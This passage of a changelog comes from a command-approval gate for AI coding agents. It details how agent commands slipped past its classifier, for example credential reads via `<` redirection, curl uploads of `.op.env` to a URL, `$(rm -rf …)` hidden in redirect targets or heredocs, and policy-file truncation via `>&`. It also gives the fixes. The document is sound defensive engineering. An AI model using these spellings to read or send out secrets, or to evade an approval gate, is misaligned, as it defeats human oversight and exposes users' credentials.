  on every cycle). It is now one short message: `Reminder: N requests are still
  waiting for you.` (`1 request is` for one), then `They are repeated below;
  buttons on older messages above still work, and nothing is answered twice.`
  by default, or `Use the buttons below; buttons on older messages above no
  longer work.` on a relayed listener (APRV-456). The line about the log is
  gone. Still one banner per start, still only before the first batch; what is
  pending and what a tap decides are unchanged.

### Harnesses

- **A Hermes record carries its harness version (APRV-419).** `hermes
  --version` prints `Hermes Agent v0.21.3 (2026.9.14) · upstream 913d4098`, and
  the U+00B7 separator made the write boundary refuse the whole line, so no
  Hermes `task.registered` or `gate.bypassed` ever carried `harness_version` and
  `approval doctor` could never compare one. A version line is now recorded as
  its printable-ASCII prefix, trimmed: everything from the first control or
  non-ASCII character is cut, and Hermes records `Hermes Agent v0.21.3
  (2026.9.14)`. A prefix over 64 characters is still refused. The schema is
  unchanged: every value the new rule records is one the old rule accepted
  whole. The fail-closed floor still reads the full installed line, because
  the prefix drops the upstream commit.

### Site

- **The judgy reviewer pages left the repository (APRV-393).** `judgy/` is
  deleted and approval.md/judgy now answers 404, with no pointer page. The
  archive is this repository's own history: commit `49574e4d` (APRV-387) is the
  last one that touches `judgy/`, and its tree there is byte-identical to the
  one deleted. The judgy research card on `approved/` and the
  `docs/README-extended.md` link went with it. The packed file list is
  unchanged (942 paths), because `judgy/` was never in the `files` list;
  `docs/README-extended.md`, which ships in the package, drops judgy from its
  directory table.

### The Hermes home's other organs (APRV-511)

- **Security: `hermes-agent/`, `plugins/` and `.op.env` are organs.** On an
  Agent Village box the agent's uid owns the whole Hermes home, and a write
  under `$HERMES_HOME/hermes-agent/` (the runtime's source install, whose
  `.env` Hermes loads into the gateway), `$HERMES_HOME/plugins/` (where the
  gate's own `av-approval` plugin and its `custody_keys.json` load from) or onto
  `$HERMES_HOME/.op.env` was `files.write.workspace`, autonomous under the
  village template. Each is now `policy.core`, by every tool (`write_file`,
  `patch`, redirections, `sed -i`, `tee`, `cp`, `mv`, `rm`, `chmod`); a read of
  `.op.env` or `hermes-agent/.env` is `account.credential`. Reads of the
  runtime's source keep their class.
- **Security: the `hermes` verbs that rewrite an organ are `policy.core`**
  (rule `hermes-organ-write`): `plugins install|update|remove|enable|disable`,
  `plugins pack install`, bare `plugins`, `config set|unset|edit|migrate`,
  `hooks revoke`, `update`, `uninstall`. A help flag keeps the launch class
  only as a flag of its own, never after `--` or as a possible flag value.
- **Security: `$HERMES_HOME` is the home without a disk pass.** `approval hook
  classify`, Claude Code and Cursor read `>> $HERMES_HOME/config.yaml` as a
  workspace write; the pure classifier now reads `$HERMES_HOME` and
  `${HERMES_HOME}` as the home, any other variable segment as possibly the
  home (organ and credential rows only), the home's names without case, and a
  `..` below the home resolved. The Hermes hook already expanded the variable.
- **Security: where a write lands.** A file tool's write is judged at its
  realpath as well as its spelling (a symlink into the home, a `..` out of a
  directory under it), for every adapter; in the Hermes disk pass a glob into
  any `policy.core` directory, a pattern naming an organ directory, and a
  variable the hook cannot expand that decides the directory are `policy.core`.
- **Security (refuter round 1): one-call spellings the lexer hid.** A `$(…)`
  in a path word now stands for an unexpanded variable instead of vanishing
  (`echo x > $(echo ~/.hermes)/plugins/…`, `cat $(echo ~/.hermes)/.env`,
  `> $(pwd)/../plugins/…`); an unquoted brace group is expanded and judged per
  word (`tee ~/.hermes/plugin{s,s}/…`, `cat ~/.hermes/.op.en{v,v}`); `curl -o`,
  `--output`, `-O`, `--output-dir` and `wget -O`, `--output-document`, `-P` and
  wget's default name are write targets; GNU `cp -t<dir>` names its
  destination; `ln` and `cp -s`/`cp -l` whose SOURCE is an organ or a
  credential plant a handle on it and take its class; and under the Hermes
  hook a side-effecting command run from inside `hermes-agent/`, `plugins/` or
  another `policy.core` directory (`git pull`, `git apply`, `npm install`,
  `git clone`), or a `git --work-tree`/`--git-dir` naming one, is
  `policy.core`. All of these were allowed on 0.4.3 as well. An unmatched
  brace is literal, as in bash, and a word whose only distance from an organ
  or a credential is a stray brace is judged as that organ. curl and wget
  long options match by unique prefix and every short cluster is parsed; a
  download carrying an option the table does not know, an ambiguous prefix,
  or a config source (`curl -K`/`--config`, `wget -e`/`--execute`/`--config`)
  is `policy.core` (rule `fetch-output-unknown`): its output cannot be known.
  `curl --method PUT` (not a curl option) moves from `network.call` to that
  class.
- **Security (refuter recheck): the rest of the spellings.** A brace sequence
  that collapses to one word (`plugin{s..s}`, `.op.en{v..v}`,
  `config.yam{l..l}`) is judged as that word in the pure classifier and the
  Hermes disk pass. The brace expander is iterative and bounded (256 words,
  1,024 expansions, a linear group scan); a word past either bound is the
  stricter class instead of a stack overflow (`hook-io`). Every file curl
  writes by option is a write target: `-o` joined onto `--output-dir`,
  `-D`/`--dump-header`, `-c`/`--cookie-jar`, `--trace`, `--trace-ascii`,
  `--libcurl`, `--etag-save`, `--stderr`, `--hsts`, `--alt-svc`, and each
  `-w '%output{FILE}'`; wget's `-o`, `-a`, `--output-file`. An output whose
  value is absent, a variable or a substitution (`curl -o "$OUT"`), or a `-w
  @FILE` format, is `policy.core` (`fetch-output-unknown`). `cp`, `mv`, `ln`
  and `install` read `-t` anywhere in a short cluster (`-vt<dir>`,
  `-rt<dir>`) and `--target-directory` by any unique prefix
  (`--target-dir=`).
- **Behavior change:** under the Hermes hook, every write whose directory or
  leading name an unexpandable variable decides is now `policy.core`, which the
  village template holds human-only, so the agent cannot run it at all:
  `mkdir -p "$OUT"`, `> "$OUT/x"`, `> "$TMPDIR/x"`, `> /tmp/$NAME.txt` and
  `> "$f"` from the workspace (recheck 3 had allowed them outside the home's
  own directories). In every adapter's pure classifier, a variable or
  substitution path whose rest names an organ or a credential (`$PWD/plugins/x`,
  `$REPO/config.yaml`, `$GIT_DIR/hooks/pre-commit`, `$DIST/.env`) is
  `policy.core` (or `account.credential` to read); `cp x
  $HERMES_HOME/.env` moves from `policy.core` to `account.credential` (the
  answer `~/.hermes/.env` already had), refused either way. No answer moves to
  a looser class.
- **Security (fix round 3, after the second recheck): a symlink then `..`, and
  the download/copy family closed by rule.** Node's `realpath` cancels `..`
  before it reads a link, so `ln -s ~/.hermes/skills k && cat k/../.op.env`
  and `write_file <ws>/p/../plugins/…` were judged beside `k`, not where the
  kernel lands. The Hermes disk pass and the file tools now also resolve each
  path component by component as the kernel does, and the stricter answer
  wins; a `..` out of something an earlier segment of the same command writes,
  links, moves, deletes or extracts into, or after a program whose file
  effects the pass does not model, or through `/proc/<pid>/cwd`, is
  `policy.core` to write and `account.credential` to read. A `curl`, `wget`,
  `cp`, `mv`, `ln` or `install` argv word the shell may still turn into an
  option (an unquoted variable or `$(…)`, a variable at a word's head quoted or
  not, an unquoted glob at its head, a brace group making a word that begins
  with `-`) makes the write target unknown: `policy.core`
  (`fetch-output-unknown`, new `copy-target-unknown`) unless it follows `--`.
  A curl or wget output holding `#<digit>` (curl's URL-glob fill) is unknown
  too, and `--output-dir` joins onto an absolute `-o`. A brace word over the
  cap whose every group is plain numbers (`echo {1..300}`, `touch f{1..300}`)
  is judged by its first word instead of refusing as a credential read; a
  letter product (`ls {a..z}{a..z}`) keeps the stricter class.
- **Behavior change (fix round 3):** `cp "$f" bak/`, `mv $tmp out`, `cp *.md
  docs/`, `curl "$URL"`, `curl -u $U:$P …` and `curl 'https://e/{a,b}' -o
  'out_#1'` are now `policy.core` in every adapter; `cp -- "$f" bak/`, `cp
  ./*.md docs/`, `curl -- "$URL"` and a quoted value keep their class. Under the
  Hermes hook a `..` out of a directory the same command made (`mkdir -p d &&
  cat d/../x`) is judged as a credential read. Nothing moves looser than 0.4.4.
- **Rebased over 0.4.4.** A `$(…)` in a word now leaves an unexpanded-variable
  sentinel, so a `>&` target made only of substitutions (`date >&$(ls)`) is
  kept at 0.4.4's `unparseable` refusal rather than read as a file; and a
  `$(…)` glued before a binary's name (`(( $(ls)date ))`, `a=($(ls)rm)`) is
  part of the command word, so it no longer reads as `date` or `rm` and is
  refused `unclassified`; and a `$(…)` that decides a `date` assignment's
  value (`TZ="$(cat .tz)" date`, `LANG=$(cat .l) date`) is refused as `TZ=$X
  date` always was, since the output could name a zone file. All only ever
  stricter than 0.4.4.
- **Security (fix round 4, M(L5f-1)): the file an upload reads, in every
  spelling.** The file a `curl` or `wget` upload or request-body option reads
  was judged only when it was a word of its own, so `curl
  --upload-file=~/.hermes/.op.env URL`, `-T<file>`, `--data=@<file>`,
  `--data-binary=@<file>`, `wget --post-file=<file>`, `--body-file=<file>` and
  `--input-file=<file>` sent a credential as `network.call`. The value
  embedded in the option word (`--opt=value`, `-Tvalue`, `-sd@value`,
  `-Ff=@value`, wget's options by unique prefix) is now judged as the
  separated value is, and the file after `@` or `<` is judged on its own in
  either spelling (`curl -F f=@.hermes/.env`, `--data @.approval/env`, `-F
  'f=@<file>;type=…'`): a credential file is `account.credential` and an
  organ its own class. An embedded value whose file the text cannot read (a
  variable, a substitution, a glob or a brace in it, or a variable where the
  `@` would be: `--upload-file="$F"`, `--data="$BODY"`) is
  `account.credential`; the separated `-T "$F"` and `-d "$BODY"` keep
  `network.call`. A download output that outranks the credential class keeps
  `policy.core`. Only ever stricter than 8f954b62.
- **Security (fix round 5, the last): a relative upload source under the
  Hermes hook.** The hook's disk pass judged operands as reads only for read
  segments, so `curl -T ../.op.env URL` from the workspace, `curl --data
  @.op.env URL` or `curl -T plugins/av-approval/_custody.py URL` from the home
  sent the file as `network.call` while `cat ../.op.env` was refused. Each file
  an upload or body option reads (`-T`, `-d @`, `-F f=@`, `--data-urlencode
  name@`, `wget --post-file`/`--body-file`/`-i`) is now judged as the read it
  is: resolved after `cd` and `~`, through symlinks and `..` by the same
  landing helpers, a credential `account.credential`, an organ or protected
  path its class, and a file outside the read scope `read.file.out_of_scope`.
  Only ever stricter than 84856f9f; the pure classifier is unchanged.
- **Security (cred-asymmetry): an unresolved read word under the Hermes
  hook.** The `$(…)` sentinel left a read word the disk pass could not expand,
  and the pass returned with no class, so a git reader (exempt from the text
  credential rule) of `$(…)/.hermes/.env` read as `read.shell`. Such a word is
  now judged by what it spells, and `account.credential` when it could name a
  credential. A RECURSIVE reader (`grep`, `rg`, `find`, `tar`, `du`, a copy,
  move or sync source) of an unresolved word is `account.credential` outright,
  because the word may land on or above a home, a profile home or an approval
  home; so is a recursive reader of a pattern the hook cannot expand, and one
  whose pattern matches a directory holding credentials. Round 3 (review-b's
  read at 05eb9720): the unresolved-word judge now drops `.` and resolves
  `..` before it looks for a literal home, counts a home's (or a profile
  home's) `hermes-agent/` as one, and treats two unknown segments in a row at
  the end as a possible credential; it also lands the word's literal prefix
  from each working directory, so a relative, `cd`'d or symlinked prefix into
  a home is judged where it lands. Bash's `~+` is read as the working
  directory, and `~-`, the directory-stack forms and `~name` as unknown. A
  recursive reader that names no path (`grep -r P`, `rg P`, `find -type f`)
  has its working directory judged as the operand. Cost: `grep`, `rg` and
  `find` count as recursive whatever their flags, so any operand of theirs
  holding a `$` (a variable pattern, a `$` regex anchor, single-quoted or not,
  in a single-file search too) now goes to a person, and so does a single-file
  read ending in two unexpanded segments (`cat "$DIR/$F"`). Only ever stricter.
  Since the merge of APRV-522 (#653), every unexpanded tilde prefix, `~+`
  included, fails closed instead. Fix round 4 (review-b's read at 305d7c3c):
  the unresolved-word judge also reads a `..` right after an unexpanded
  segment as cancelling it, which is its own one-segment model, so a round
  trip through a span back to a home's `profiles/` is judged where it lands;
  the walk test reads a short option it does not know (and ripgrep's
  one-letter maximum-depth option) as taking the next word, as it already
  read an unknown long option; and a pattern in the `hermes-agent/` or
  `profiles/` directory component under a home, before a credential, is a
  credential read where the hook cannot list the home. Only ever stricter.
  Fix round 5 (review-b's read at cbeaf709, M1): that pattern test judges
  each combination of directory patterns once, in a loop, where round 4
  recursed with no bound (work factorial in the count of such patterns, and
  a hook stopped by its harness's timeout lets the call through on Claude
  Code); a word with more than four such patterns is a credential read
  without being judged, so it fails closed.
- **Conformance.** `command-class` 1.9.0 (one hundred and forty new
  vectors, thirty-two of them unmoved controls; no existing vector
  expectation moved, 0.4.4's 1.7.0 set and APRV-517's 1.8.0 `push-*` set
  included; one 0.4.4 test row, `TZ="$(cat .tz)" date`, tightened, see the
  rebase bullet). Totals 896/896.
  SPEC.md §5.2's organ list amended, pending sign-off.

### Upgrade order

- **Agent Village:** publish 0.4.6 and read its integrity back, then the
  control plane pins `APPROVAL_MD_VERSION=0.4.6` and its
  `APPROVAL_MD_INTEGRITY`, then one update per box. A box still on 0.4.5 keeps
  the 0.4.5 holes and the old Telegram copy. Only after every box is on 0.4.6
  may a policy there carry an `exec` block; without one, `exec.code` stays
  closed. The checkpoint rebake follows later and is not on the critical path.

## 0.4.5 — 2026-10-17

0.4.5 carries exactly 0.4.4's content. It is the first published release of
that content, so an install moving up from 0.4.3 gets every change in the
`## 0.4.4` section of `CHANGELOG.md`, the security fixes first.

0.4.4 was tagged (`v0.4.4`, at `5e8db0ea`) but never published to npm. When
the release workflow verified the tag, main had already moved on, so the
publish binding, which requires the tag and current main to be the same commit,
refused it before anything reached the registry. That is the binding working as
designed. The trusted-publishing runbook says a tag that fails the identity
checks is neither moved nor deleted, and the release takes a new version. So
`v0.4.4` stays where it is, with no npm package and no GitHub Release, and
`approval-md@0.4.4` does not exist on the registry.

### What is in it

- **Every change in the `## 0.4.4` section of `CHANGELOG.md`.** In short:
  - the 0.4.3 classifier holes are closed: credential reads through `<`
    (APRV-503); `$(…)` in a redirection target; `>&WORD` onto a file; `$(…)`
    in an unquoted heredoc body and `$` in a heredoc delimiter (APRV-504); and
    a word-initial `#` (APRV-508);
  - `date` in its display forms, and the system-information readers
    (`uptime`, `whoami`, `hostname`, `df`, `free`, `seq`, `paste`, `[`), are
    `read.shell` (APRV-508);
  - conformance: `command-class` 1.7.0.
- **Nothing else.** Between the `v0.4.4` tag and this release, main changed
  only in `backlog/` and `metrics/`, and neither ships in the package. Apart
  from the version strings (`package.json`, `package-lock.json`, `VERSION` in
  `src/cli/wordmark.ts`, `APPROVALD_VERSION` in `src/daemon/git-evidence.ts`),
  the package's source is byte for byte what `5e8db0ea` carries.

### Behavior changes for an existing policy

- Against 0.4.3: the ones listed in the 0.4.4 section.
- Against the `v0.4.4` tag: none. The only visible difference is the version
  string, which shows in the CLI banner and in the `approvald 0.4.5` author
  name on the daemon's evidence commits.

### What did not change

- No SPEC class change, no policy key, no schema file, no refusal code, as for
  0.4.4.

### Upgrade order

- **Agent Village:** publish 0.4.5 and read its integrity back, then the
  control plane pins `APPROVAL_MD_VERSION=0.4.5` and its
  `APPROVAL_MD_INTEGRITY`, then one update per box (the overlay roll that
  carries the date-timestamp change does this). Set the pins before that roll,
  or it installs 0.4.3 again. A pin that names 0.4.4 cannot install, because
  that version was never published. The checkpoint rebake follows later and
  is not on the critical path.

## 0.4.4 — 2026-10-12

### Security

**Holes in 0.4.3 that this release closes.** Each one let a command run that
the classifier never classified, or classified as a read. Upgrade every
install that relies on the hook for enforcement.

- `cat < ~/.hermes/.env` and other credential reads through a `<` redirection
  were `read.shell` (APRV-503).
- A `$(…)` in a redirection target ran unclassified: `cat a < "x$(rm -rf y)"`
  was `read.shell` (APRV-508).
- `>&WORD` onto a file was read as a descriptor dup: `cat /dev/null >&
  APPROVAL.md` truncated the policy file as `read.shell` (APRV-508).
- An unquoted heredoc body's `$(…)` ran unclassified, and a heredoc delimiter
  carrying `$` hid the commands after bash's real terminator (APRV-504,
  APRV-508).
- A `#` that begins a word was read as text, so `cat #<<EOF` hid the next
  lines' commands as a heredoc body bash never opens (APRV-508).

The entries below give the detail.

- **A credential file read through an input redirection is
  `account.credential` (APRV-503).** The classifier judged a reader's named
  arguments against the credential tier and ignored its `<` target, so `cat
  ~/.hermes/.env` was `account.credential` while `cat < ~/.hermes/.env`, `cat <
  .approval/env` and `head -1 < /home/hermes/.hermes/auth.json` were
  `read.shell`, which is autonomous under the Agent Village template. The same
  hole covered `echo "$(< ~/.hermes/.env)"`, the bash idiom whose inner command
  is nothing but the redirection. Now every `<` target, at any descriptor (`0<`,
  `3<`), is put through the check a named argument goes through, at the same
  place in the order: a credential target is `account.credential` with the
  target bound (rule `credential-path`) for any binary, `tee out.txt <
  .approval/env` included. A credential path, named or redirected, never
  lowers a `log.mutate` or `policy.core` answer: when the segment also names a
  protected path of either class, it answers what it answers without the
  credential word. So `rm -rf .approval/log < .approval/env` stays
  `log.mutate`, which the open window refuses with no policy consulted, and
  `cp x APPROVAL.md < .approval/env` stays `policy.core`. The same rule now
  gates the named-argument tier, which had the flaw on 0.4.3:
  `cp .approval/env .approval/log/events.jsonl` was `account.credential`, which
  an open window over a policy that does not load let through, and it is
  `log.mutate`. A segment naming both a credential path and a `log.mutate` or
  `policy.core` path carries both classes (the protected one first, the
  credential read as a second entry over the same text), so a policy that holds
  `account.credential` stricter than the protected class still refuses it and
  `cp .approval/env APPROVAL.md` stays `account.credential` in either direction,
  as SPEC.md §7 says. A bare `< file` is the same read, so the `$(< file)`
  substitution now taints its segment and is refused `opaque`; a secret-named
  variable in any redirection target is `credential-env`; and `sudo cat <
  .approval/env` stays an opaque refusal. In an effectful segment a protected
  `<` target joins the positional protected-path scan, so `node x.js <
  APPROVAL.md` is `policy.core`; under a reader it stays a read, as `cat
  APPROVAL.md` is. A here-string (`<<<`) was refused `unparseable` before this
  change and still is, now with its own detail. No new class and no new rule
  id. The Hermes hook's disk pass already resolved `<` targets against the
  call's `workdir`, so `cat < .env` run from the home was refused there; the
  pure classifier and `approval hook classify` now agree with it. The write
  side needed nothing: `> ~/.hermes/.env` and `>> .approval/policy` were
  already `policy.core` (APRV-198) and are now pinned beside the read side.
- **Conformance.** `command-class` 1.6.0 (twenty-seven new vectors, three of
  them refusal controls; no existing expectation moved). Totals 580/580.

- **Heredocs: an unquoted body's substitutions are classified, and a
  delimiter carrying `$` is refused (APRV-504, folded into APRV-508). Both
  were holes in 0.4.3.** The lexer skipped every heredoc body as data, but
  bash expands an unquoted body (`<<EOF`) when it reads it, so `cat <<EOF`
  with `$(rm -rf y)` or `$(cat ~/.hermes/.env)` in the body was `read.shell`.
  Its `$(…)` now go through the recursive check, and a backtick or an
  arithmetic expansion there is `opaque`, as inside double quotes. A quoted
  delimiter (`<<'EOF'`, `<<"EOF"`, `<<\EOF`) keeps the body inert. And bash
  takes a delimiter literally while the lexer set a `$(…)` in it aside, so
  `cat <<$(x)` ended the body at a line bash never looks for and every command
  after bash's real terminator was swallowed unclassified: a delimiter
  carrying `$` or a backtick is now refused `unparseable`.
- **A `#` that begins a word is a comment, as bash reads it (APRV-508). This
  was a hole in 0.4.3.** The lexer read `#` as an ordinary word character, so
  `cat #<<EOF` opened a heredoc that bash never sees (bash ends the line at
  the `#`), and the commands on the lines after it were swallowed as body and
  never classified. Found by a new shell differential test
  (`tests/command-class-shell-differential.test.ts`) that runs every command
  string through a real bash with stub-only `PATH` and checks that nothing
  the classifier admits runs a command it did not classify.
- **A command substitution in a redirection target is classified (APRV-508,
  PR #636 recheck M-R1). This was a hole in 0.4.3.** The classifier walked
  the `$(…)` in a segment's words and never the ones in its redirection
  targets, which the shell expands the same way and runs before the command
  starts. So `cat a < "x$(rm -rf y)"` was `read.shell` and `cat a >
  x$(rm -rf y)` was `files.write.workspace` with the `rm` unclassified, on
  0.4.3. Every target's substitutions now go through the same recursive check
  as an argument's: a refused inner command refuses the segment, and one that
  is not a read makes it `opaque`.
- **`>&WORD` to a file is a write (APRV-508, PR #636 refutation M1).** The
  lexer skipped every `>&`/`<&` as a descriptor dup, but bash reads `>&WORD`
  with a WORD that is not a descriptor as `>WORD 2>&1`. So `cat /dev/null >&
  APPROVAL.md` truncated the policy file while classifying `read.shell` (on
  0.4.3 too). Now the word after `>&` is read in full: digits with an
  optional trailing `-`, or a lone `-`, is a dup or close as before; any other
  word is a write redirection, judged by the protected-path and write checks
  (`policy.core` for the policy file). After `<&`, a word that is not a
  descriptor is refused `unparseable`.
- **A bare steering assignment is not a read (APRV-508, refutation S1).**
  `TZ=…`, `TZDIR=…`, `PATH=…`, `LOCPATH=…`, `GCONV_PATH=…`, `LANG=…`,
  `LANGUAGE=…`, `LC_*=…`, `LD_*=…`, `HOME=…` and `CDPATH=…` in a segment of
  their own, or set through `printf -v NAME`, reach every
  later command when the variable is exported, so `PATH=/tmp/x; cat f` and
  `TZ=/etc/x; date` are `unclassified` rather than `read.shell`. Other bare
  assignments (`NOW=$(date +%s)`) still read.
- **`test` and `[` refuse an array subscript (APRV-508, refutation S3).** bash
  evaluates a `-v`/`-R` operand's subscript as arithmetic, `$(…)` included, so
  `test -v 'a[$(id)]'` runs a command. Such an operand, and an unquoted
  substitution (whose output the shell splits into words), is `unclassified`.

### Classifier

- **`date` reads the clock (APRV-508).** `date` was `unclassified`, so a hosted
  agent behind the gate could not tell what day it was: `date` was refused
  `hook-unclassified` and the `python3 -c` fallback `hook-opaque`. A new shape
  row, `date-read`, answers `read.shell` for the display forms only, through
  an exact-spelling allow-grammar read for GNU and uutils `date` at once (the
  hosted boxes run uutils 0.10): a bare `date`, one `+FORMAT` operand,
  `-u`/`--utc`/`--universal`, `-R`/`--rfc-2822`/`--rfc-email`,
  `-I[precision]`/`--iso-8601[=precision]`, `--rfc-3339 precision`,
  `-d`/`-ud`/`--date STRING`, `--debug`, `--resolution`, `--help`,
  `--version`, the clusters `-uR`/`-Ru` and no others, each flag at most once,
  and `TZ=Zone date`. The zone and locale variables are the only assignments
  admitted, and only with values that name no file. Every setting form (`-s`,
  `--set`, a bare `MMDDhhmm[[CC]YY][.ss]` operand, `--`), every form that opens
  a file (`-f`, `-r` in any spelling, a zone path in `TZ` or in a `TZ="…"`
  inside a `-d` string), a value starting with `-`, an attached short value,
  abbreviations, unlisted clusters, words carrying `$`, backticks, globs or
  braces, and a `date` spelled from outside the system binary directories
  (`./date`) keep the `unclassified` refusal. `timedatectl` and `python3 -c`
  are unchanged.
- **The system-information readers (APRV-508).** `uptime`, `whoami`,
  `hostname`, `df`, `free`, `seq` (at most 100,000 values) and `paste` are
  `read.shell` in their display forms, each through its own strict allow-grammar (`sysinfo-read`,
  `hostname-read`, `df-read`, `free-read`, `seq-read`, `paste-read`): exact
  flag spellings, listed clusters only, no `--`, no option twice, operands only
  where the tool's grammar names one (numbers for `seq`, files for `paste`,
  read-scoped as `cat`'s are). `hostname NAME` and `hostname -F FILE` SET the
  host name and stay `unclassified`, as do `uptime FILE`, `df PATH`, `free -s`
  and every other form outside the grammars. A differential test runs every
  admitted argv from a mixed alphabet against GNU coreutils and, when
  `APPROVAL_DIFF_UUTILS` names it, uutils coreutils.
- **`[` reads as `test` does (APRV-508).** It joins the `read-shell` row.

### Conformance

- `command-class` 1.7.0: eighty-nine new vectors (APRV-508), every one a new
  input; no committed expectation moved. 1.6.0 (APRV-503) is listed under
  Security above.

### Behavior changes for an existing policy

- **Some answers move to a stricter class** (APRV-508 refutation): a command
  with `>&WORD` onto a file moves from its read class to the write class of
  that file (`policy.core` for the policy file); `<&WORD` with a non-descriptor
  word, a bare steering assignment, `test`/`[` with a `-v`/`-R` subscript or an
  unquoted substitution move from `read.shell` to a refusal.
- **Some answers move to a looser class, on purpose** (APRV-508): `date`,
  `uptime`, `whoami`, `hostname`, `df`, `free`, `seq` and `paste` in their
  display forms, and `[`, move from `unclassified` to `read.shell`. No form
  that sets the clock or the host name, or that opens a file other than
  `paste`'s scoped operands, moves.
- **No other answer moves to a looser class.** A command whose `<` target is a
  credential file moves from `read.shell` (or `unclassified`,
  `files.write.workspace`, `network.call`, `vcs.commit.branch` or `exec.local`,
  by binary) to `account.credential`, which every shipped policy holds
  human-only, except where the segment also names a `log.mutate` or
  `policy.core` path: those keep the answer they have without the `<` (the
  protected class, or the refusal for a binary the table does not know). A
  command naming a credential file beside a `log.mutate` or `policy.core` path
  (`cp .approval/env .approval/log/events.jsonl`, `cp .approval/env
  APPROVAL.md`) now carries that protected class first, with
  `account.credential` kept beside it. An
  effectful command fed a protected file through `<` moves from its own class
  to the file's protected class. A command substitution
  that is nothing but `< credential` moves from inert to an `opaque` refusal.

### What did not change

- No SPEC class change, no policy key, no schema file, no refusal code. Every
  new answer uses a class the taxonomy already had (`read.shell`, the write
  and protected classes) or a refusal it already produced (`unclassified`,
  `opaque`, `unparseable`).

### Upgrade order

- **Agent Village:** publish 0.4.4 and read its integrity back, then the
  control plane pins `APPROVAL_MD_VERSION=0.4.4` and its
  `APPROVAL_MD_INTEGRITY`, then one update per box (the overlay roll that
  carries the date-timestamp change does this). Set the pins before that roll,
  or it installs 0.4.3 again. The checkpoint rebake follows later and is not
  on the critical path.

## 0.4.3 — 2026-10-07

### Harnesses

- **A Hermes resident's agent can run the overlay's skill scripts under
  enforcement (APRV-502).** The overlay's AGENTS.md runs every skill script
  through `terminal`, and the first two are the gates of a resident's first
  message (`bun skills/agent-profile/scripts/profile.ts`,
  `bun skills/index-network/scripts/welcome.ts`). The command classifier knew
  `bun` only through its package-manager rows and had no row for `python3` at
  all, so on 0.4.2 under `APPROVALD_ENFORCE=1` every one of them was denied
  `hook-unclassified`, and residents got the fallback welcome and the default
  name. Two rules now classify an interpreter running a skill script as
  `exec.local`, with the script path bound: `skill-script` (bun, python,
  python3) and `node-skill-script` (the `node` row). The script must be
  `skills/<skill>/scripts/<file>` (relative, `./` allowed) or an absolute path
  ending `.hermes[/profiles/<p>]/skills/<skill>/scripts/<file>`; flags before
  it come from a short allowlist of inert flags (`bun --bun`, `python3 -I`, and
  a few more). Inline code, stdin, `python3 -m`, any other flag, a
  `--flag=value`, a `..` or `.` segment, a glob, a variable, a substituted word,
  any `NAME=value` assignment before the interpreter, and a path outside those
  two roots keep the earlier refusal. The assignment rule is there because
  `BUN_OPTIONS='--cwd ../x'` makes bun run a different directory's file, and
  `NODE_OPTIONS`, `PYTHONPATH`, `PYTHONSTARTUP` and `HOME` load other code or
  move the home; even `NO_COLOR=1` declines, since the rule cannot tell a
  harmless variable from one of those. Every protected
  and credential tier still answers first: a script under
  `$HERMES_HOME/scripts/` is not this shape, and a path under `.approval`,
  `agent-hooks/`, `config.yaml` or `.env` in the segment keeps `policy.core` or
  `account.credential`. Both rule ids are in `CODE_EXECUTING_RULES`, so
  `APPROVAL_HOOK_REQUIRE_SANDBOX` covers them.
- **The hook checks a skill script against the disk, and only tightens.** From
  the call's working directory (the Hermes `workdir`), the real script must sit
  under the real `skills/<skill>/scripts/` directory it was spelled in, and no
  component of `skills/<skill>/scripts` may itself be a symlink (a symlinked
  working directory or Hermes home is fine). Anything else is refused
  `hook-unclassified` with the landing named, and that includes a real path on
  a protected or credential file: the direct spelling of such a path through
  `bun` or `python3` is refused by the classifier, so the symlinked spelling is
  refused too rather than taking the file's class. Where the hook cannot read the path
  (EACCES) or the file is absent, the text answer stands and a note says so.
  That is the hosted case: under co-location the daemon user cannot read the
  resident's 0700 home, so there the text check is the whole check.
  `docs/hermes-hook.md` and `docs/claude-code-hook.md` state the rule and this
  limit.

### Daemon

- **The live-draw wait is 2000 ms, from 500 (`DRAW_TIMEOUT_MS`).** The daemon
  answers a draw on the same event loop that runs `decide()` and `tick()`, so a
  healthy daemon on a loaded box could miss the half-second window and the
  asking child recorded `stale` for a daemon that was only busy (seen on the
  Agent Village fleet on 2026-10-06; the #627 harness covers the wait). One
  constant; the follow-up that takes `decide()` and `tick()` off the draw loop
  and records `draw-daemon-busy` distinctly from `stale` is its own task.

### Behavior changes for an existing policy

- **`node skills/<skill>/scripts/<file>` moves from `files.write.workspace` to
  `exec.local`.** On 0.4.2 it was rule `node-script`, class
  `files.write.workspace`; on 0.4.3 it is `node-skill-script`, class
  `exec.local`. Wherever a policy resolves the two classes differently, the
  answer moves with them: in this repository's own policy
  (`files.write.workspace` autonomous, no `exec.local` line, defaults manual) an
  unattended call becomes a question, and in a policy where `exec.local` is the
  looser of the two it becomes looser. Every other `node` argv keeps
  `node-script`, including a skill script behind an assignment prefix or a flag
  off the allowlist.
- **A `say` entry for `exec.local` changes meaning.** `exec.local` is now in
  `CLASSIFIER_CLASSES`, so the minimal card phrases its payload itself
  ("run a command"). A `channels.<channel>.prompt.say.exec.local` entry that
  carries `does` loaded on 0.4.2 and is refused on 0.4.3 (`prompt-say-kind`,
  `schema-invalid`), so a policy carrying one stops loading on upgrade and fails
  closed (everything manual, and the hook answers `policy-unavailable`). The
  reverse flips too: an entry with only `quote` or `note`, refused on 0.4.2
  (`prompt-say-does`), loads on 0.4.3. No policy in this repository carries
  such an entry; one that does should drop the `does` key before upgrading.

### What did not change

- No SPEC class change: `exec.local` is SPEC §7's existing class for "scripts
  inside the workspace", which no classifier row emitted until now. No policy
  key, no schema file, no refusal code, no conformance version; the one
  load-time difference is the `say` entry above. A policy with no
  `exec.local` line resolves it by `defaults.autonomy` like any other class,
  so a policy whose defaults are not autonomous needs an `exec.local` line for
  these calls to run unattended. Nothing depends on `HERMES_HOME`, which the
  daemon under `approval serve` does not carry.

### Upgrade order

- **Agent Village:** the control plane pins `APPROVAL_MD_VERSION=0.4.3` and
  its `APPROVAL_MD_INTEGRITY`, then one update per box. The checkpoint rebake
  follows later and is not on the critical path. Nothing in a policy has to
  change first unless it carries a `say` entry for `exec.local` with a `does`
  phrase (above), and a box still on 0.4.2 keeps denying skill scripts exactly
  as it does today.

## 0.4.2 — 2026-10-06

### Policy

- **The `delegation` block is reserved, validated and inert (APRV-500).** A
  policy may carry one top-level `delegation` block, `{model, classes,
  max_autonomy, daily_cap, escalate_on, advice, reviewers}`, the shape the judge
  (a pinned model reviewer, adviser and delegated approver) will take in a later
  release. This core implements none of it. The block loads only in its off
  form (`model: null`, every list empty, `max_autonomy: manual`, `daily_cap:
  0`, `advice: false`, or simply `{}`), which changes no resolution, request
  or record. Any other value fails the policy closed with the new load code
